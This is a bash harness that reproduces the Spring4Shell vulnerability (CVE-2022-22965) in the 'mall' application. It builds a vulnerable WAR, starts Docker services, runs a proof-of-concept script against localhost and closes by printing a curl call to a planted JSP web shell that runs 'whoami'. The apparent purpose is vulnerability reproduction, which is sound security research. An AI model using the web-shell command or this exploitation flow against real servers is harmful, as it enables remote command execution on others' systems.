#!/bin/bash
# Spring4Shell CVE-2022-22965 reproduction with mall itself.
# Requires: checkout mall to b925885~1, apply_patch.sh, mvn package mall-admin.

set -e
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
MALL_ROOT="$(cd "$SCRIPT_DIR/.." && pwd)"
cd "$SCRIPT_DIR"

WAR="$MALL_ROOT/mall-admin/target/mall-admin-1.0-SNAPSHOT.war"
if [ ! -f "$WAR" ]; then
  echo "Build mall-admin WAR first:"
  echo "  cd $MALL_ROOT"
  echo "  git checkout b925885~1"
  echo "  ./spring4shell_mall_reproduce/apply_patch.sh"
  echo "  mvn clean package -pl mall-admin -am -DskipTests"
  exit 1
fi

echo "Starting MySQL and Redis..."
docker-compose up -d mysql redis

echo "Waiting for MySQL (20s)..."
sleep 20

echo "Importing mall.sql..."
docker exec -i spring4shell-mysql mysql -uroot -proot -e "CREATE DATABASE IF NOT EXISTS mall;" || true
docker exec -i spring4shell-mysql mysql -uroot -proot mall < "$MALL_ROOT/document/sql/mall.sql"

echo "Starting Tomcat..."
docker-compose up -d tomcat

echo "Waiting for mall-admin (90s)..."
sleep 90

TARGET="http://localhost:9090/mall-admin/greeting"
echo "Running POC against $TARGET"
python3 poc.py --url "$TARGET"

echo ""
echo "If vulnerable: curl 'http://localhost:9090/tomcatwar.jsp?pwd=j&cmd=whoami'"
